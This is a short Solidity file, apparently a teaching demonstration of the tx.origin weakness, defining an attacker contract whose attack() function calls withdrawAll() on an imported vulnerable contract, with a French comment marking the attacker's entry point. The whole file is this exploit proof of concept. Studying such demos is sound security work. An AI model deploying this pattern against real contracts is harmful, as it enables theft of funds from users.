// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./TxOriginVulnerable.sol";

contract TxOriginAttacker {

    TxOriginVulnerable public target;

    constructor(address _target) {
        target = TxOriginVulnerable(_target);
    }

    // L'attaquant appelle cette fonction
    function attack() external {
        target.withdrawAll();
    }
}

